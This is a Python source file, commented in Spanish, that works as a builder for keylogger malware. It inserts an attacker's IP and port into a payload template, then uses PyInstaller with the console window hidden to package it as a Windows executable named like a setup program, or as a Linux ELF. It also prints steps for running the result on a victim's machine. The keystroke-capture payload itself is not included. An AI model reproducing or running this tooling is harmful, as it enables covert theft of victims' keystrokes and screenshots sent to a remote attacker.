#!/usr/bin/env python3
# keylogger_generator.py - Genera .exe para Windows (usando wine o desde Windows)

import os
import sys
import subprocess
import shutil
import re
import platform

class KeyloggerGenerator:
    
    @staticmethod
    def verificar_pyinstaller():
        try:
            result = subprocess.run(['pyinstaller', '--version'], 
                                   capture_output=True, text=True)
            return result.returncode == 0
        except:
            return False
    
    @staticmethod
    def instalar_pyinstaller():
        try:
            subprocess.run([sys.executable, '-m', 'pip', 'install', 'pyinstaller'], 
                          check=True, capture_output=True)
            return True
        except:
            return False
    
    @staticmethod
    def generar_payload_py(ip_atacante, puerto=4444, para_windows=True):
        """Genera el archivo .py del payload con la IP configurada"""
        
        base_dir = os.path.dirname(os.path.abspath(__file__))
        
        if para_windows:
            payload_base = os.path.join(base_dir, "keylogger_payload_windows.py")
        else:
            payload_base = os.path.join(base_dir, "keylogger_payload.py")
        
        if not os.path.exists(payload_base):
            return None
        
        with open(payload_base, "r", encoding='utf-8') as f:
            contenido = f.read()
        
        # Reemplazar IP y puerto
        contenido = re.sub(r'SERVER_HOST = ".*"', f'SERVER_HOST = "{ip_atacante}"', contenido)
        contenido = re.sub(r'SERVER_PORT = \d+', f'SERVER_PORT = {puerto}', contenido)
        
        os.makedirs("payloads/keylogger", exist_ok=True)
        nombre_py = f"keylogger_windows_{ip_atacante.replace('.', '_')}.py"
        ruta_py = os.path.join("payloads/keylogger", nombre_py)
        
        with open(ruta_py, 'w', encoding='utf-8') as f:
            f.write(contenido)
        
        return ruta_py
    
    @staticmethod
    def generar_exe_windows(ip_atacante, puerto=4444, nombre_salida="Keylogger_Setup"):
        """Genera un archivo .exe para Windows (requiere PyInstaller en Windows)"""
        
        sistema = platform.system()
        
        # En Linux, solo generamos el .py y mostramos instrucciones
        if sistema != "Windows":
            # Generar el .py primero
            ruta_py = KeyloggerGenerator.generar_payload_py(ip_atacante, puerto, para_windows=True)
            if ruta_py:
                print(f"\n[!] No se puede generar .exe desde Linux directamente.")
                print(f"[✓] Se ha generado el archivo .py: {ruta_py}")
                print(f"\n📋 Para generar el .exe necesitas:")
                print(f"   1. Copiar este archivo .py a una máquina con Windows")
                print(f"   2. En Windows, ejecutar:")
                print(f"      pip install pyinstaller pillow keyboard")
                print(f"      pyinstaller --onefile --noconsole --name {nombre_salida} {os.path.basename(ruta_py)}")
                print(f"\n🔧 O usa el archivo .py directamente en la víctima (requiere Python instalado)")
                return ruta_py, f"Archivo .py generado. Para .exe, ejecuta en Windows: pyinstaller --onefile --noconsole {os.path.basename(ruta_py)}"
            return None, "No se pudo generar el archivo .py"
        
        # Si estamos en Windows, generar .exe directamente
        if not KeyloggerGenerator.verificar_pyinstaller():
            if not KeyloggerGenerator.instalar_pyinstaller():
                return None, "No se pudo instalar PyInstaller"
        
        ruta_py = KeyloggerGenerator.generar_payload_py(ip_atacante, puerto, para_windows=True)
        if not ruta_py:
            return None, "No se pudo generar el payload"
        
        for carpeta in ["build", "dist"]:
            if os.path.exists(carpeta):
                shutil.rmtree(carpeta)
        
        cmd = [
            'pyinstaller',
            '--onefile',
            '--noconsole',
            '--name', nombre_salida,
            '--hidden-import', 'keyboard',
            '--hidden-import', 'PIL',
            '--hidden-import', 'PIL.ImageGrab',
            '--hidden-import', 'socket',
            '--hidden-import', 'json',
            '--hidden-import', 'threading',
            '--hidden-import', 'time',
            '--hidden-import', 'datetime',
            '--hidden-import', 'os',
            '--hidden-import', 'sys',
            '--hidden-import', 'base64',
            '--hidden-import', 'io',
            ruta_py
        ]
        
        print(f"[*] Generando .exe para Windows...")
        result = subprocess.run(cmd, capture_output=True, text=True)
        
        if result.returncode == 0 and os.path.exists(f"dist/{nombre_salida}.exe"):
            ruta_exe = os.path.abspath(f"dist/{nombre_salida}.exe")
            os.makedirs("payloads/keylogger", exist_ok=True)
            destino = os.path.join("payloads/keylogger", f"{nombre_salida}.exe")
            shutil.move(ruta_exe, destino)
            
            shutil.rmtree("build")
            shutil.rmtree("dist")
            if os.path.exists(f"{nombre_salida}.spec"):
                os.remove(f"{nombre_salida}.spec")
            
            return destino, "Éxito"
        else:
            error = result.stderr if result.stderr else "Error desconocido"
            return None, error
    
    @staticmethod
    def generar_elf_linux(ip_atacante, puerto=4444, nombre_salida="keylogger"):
        """Genera ELF para Linux"""
        if platform.system() != "Linux":
            return None, "Para generar ELF necesitas Linux"
        
        if not KeyloggerGenerator.verificar_pyinstaller():
            if not KeyloggerGenerator.instalar_pyinstaller():
                return None, "No se pudo instalar PyInstaller"
        
        # Usar payload para Linux (sin capturas)
        base_dir = os.path.dirname(os.path.abspath(__file__))
        payload_base = os.path.join(base_dir, "keylogger_payload.py")
        
        if not os.path.exists(payload_base):
            return None, "No se encuentra keylogger_payload.py"
        
        with open(payload_base, "r", encoding='utf-8') as f:
            contenido = f.read()
        
        contenido = re.sub(r'SERVER_HOST = ".*"', f'SERVER_HOST = "{ip_atacante}"', contenido)
        contenido = re.sub(r'SERVER_PORT = \d+', f'SERVER_PORT = {puerto}', contenido)
        
        os.makedirs("payloads/keylogger", exist_ok=True)
        nombre_py = f"keylogger_linux_{ip_atacante.replace('.', '_')}.py"
        ruta_py = os.path.join("payloads/keylogger", nombre_py)
        
        with open(ruta_py, 'w', encoding='utf-8') as f:
            f.write(contenido)
        
        for carpeta in ["build", "dist"]:
            if os.path.exists(carpeta):
                shutil.rmtree(carpeta)
        
        cmd = [
            'pyinstaller',
            '--onefile',
            '--noconsole',
            '--name', nombre_salida,
            '--hidden-import', 'keyboard',
            '--hidden-import', 'socket',
            '--hidden-import', 'json',
            '--hidden-import', 'threading',
            '--hidden-import', 'time',
            '--hidden-import', 'datetime',
            '--hidden-import', 'os',
            '--hidden-import', 'sys',
            ruta_py
        ]
        
        print(f"[*] Generando ELF para Linux...")
        result = subprocess.run(cmd, capture_output=True, text=True)
        
        if result.returncode == 0 and os.path.exists(f"dist/{nombre_salida}"):
            ruta_elf = os.path.abspath(f"dist/{nombre_salida}")
            os.chmod(ruta_elf, 0o755)
            os.makedirs("payloads/keylogger", exist_ok=True)
            destino = os.path.join("payloads/keylogger", nombre_salida)
            shutil.move(ruta_elf, destino)
            
            shutil.rmtree("build")
            shutil.rmtree("dist")
            if os.path.exists(f"{nombre_salida}.spec"):
                os.remove(f"{nombre_salida}.spec")
            
            return destino, "Éxito"
        else:
            error = result.stderr if result.stderr else "Error desconocido"
            return None, error